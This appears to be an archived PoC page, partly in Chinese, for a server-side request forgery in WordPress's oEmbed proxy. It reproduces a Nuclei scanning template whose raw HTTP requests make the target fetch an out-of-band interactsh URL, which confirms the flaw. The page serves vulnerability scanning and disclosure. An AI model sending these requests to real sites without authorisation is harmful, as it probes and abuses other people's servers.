---
title: 'wordpress-ssrf-oembed: Wordpress Oembed Proxy - Server-side request forgery'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: wordpress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-ssrf-oembed.yaml
biupoc_url: https://poc.biu.life/ti/MDCMeTMrx38Ei4UWahk4UmZWDlKJUttrVHqex-yN-MXFH71smsjlhygjzKVo1suFhyFAC4fOOXBlyLaW0FkIJEHsNBUL_KHT7f5gj7PpWZalRqEBRZUNVFk
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_ssrf_oembed/
- https://github.com/WadQamar10/Templates/blob/main/wordpress-ssrf-oembed.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-ssrf-oembed.yaml
- https://patchstack.com/articles/exploring-the-unpatched-wordpress-ssrf/
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/wordpress.html
- https://beaglesecurity.com/blog/vulnerability/Wordpress-ssrf.html
- https://www.invicti.com/web-application-vulnerabilities/wordpress-server-side-request-forgery-3-7-6-1-1
- https://wpscan.com/vulnerability/894714e0-e582-4ae8-86d2-9826604bd823/
---

# wordpress-ssrf-oembed: Wordpress Oembed Proxy - Server-side request forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MDCMeTMrx38Ei4UWahk4UmZWDlKJUttrVHqex-yN-MXFH71smsjlhygjzKVo1suFhyFAC4fOOXBlyLaW0FkIJEHsNBUL_KHT7f5gj7PpWZalRqEBRZUNVFk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wordpress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The oEmbed feature in WordPress allows embedding content from external sources, and if it's not properly secured, it could be exploited for SSRF.

## PoC

```yaml
id: wordpress-ssrf-oembed

info:
  name: Wordpress Oembed Proxy - Server-side request forgery
  author: dhiyaneshDk
  severity: medium
  description: The oEmbed feature in WordPress allows embedding content from external sources, and if it's not properly secured, it could be exploited for SSRF.
  reference:
    - https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/wordpress.html
    - https://github.com/incogbyte/quickpress/blob/master/core/req.go
  classification:
    cpe: cpe:2.3:a:wordpress:wordpress:*:*:*:*:*:*:*:*
    cwe-id: CWE-918
  metadata:
    max-request: 2
    vendor: wordpress
    product: wordpress
    fofa-query: body="oembed" && body="wp-"
  tags: wordpress,ssrf,oast,oembed,vuln

http:
  - raw:
      - |
        GET /wp-json/oembed/1.0/proxy HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /wp-json/oembed/1.0/proxy?url=http://{{interactsh-url}} HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_1
        words:
          - 'rest_missing_callback_param'

      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 490a00463044022066a9b4228b9c6b6338b043ad0f3d4f7f9f1c89a943e821ba2c721f01de03f6bd02202526c2f646821e6d7b989cfdbbb89308ed92f8bae20008a2a792347145227474:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-ssrf-oembed-wordpress-oembed-proxy-server-side-request-forgery.yaml`](../../pocs/2025/2025_wordpress-ssrf-oembed-wordpress-oembed-proxy-server-side-request-forgery.yaml)


## 参考链接

- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_ssrf_oembed/
- https://github.com/WadQamar10/Templates/blob/main/wordpress-ssrf-oembed.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-ssrf-oembed.yaml
- https://patchstack.com/articles/exploring-the-unpatched-wordpress-ssrf/
- https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/wordpress.html
- https://beaglesecurity.com/blog/vulnerability/Wordpress-ssrf.html
- https://www.invicti.com/web-application-vulnerabilities/wordpress-server-side-request-forgery-3-7-6-1-1
- https://wpscan.com/vulnerability/894714e0-e582-4ae8-86d2-9826604bd823/
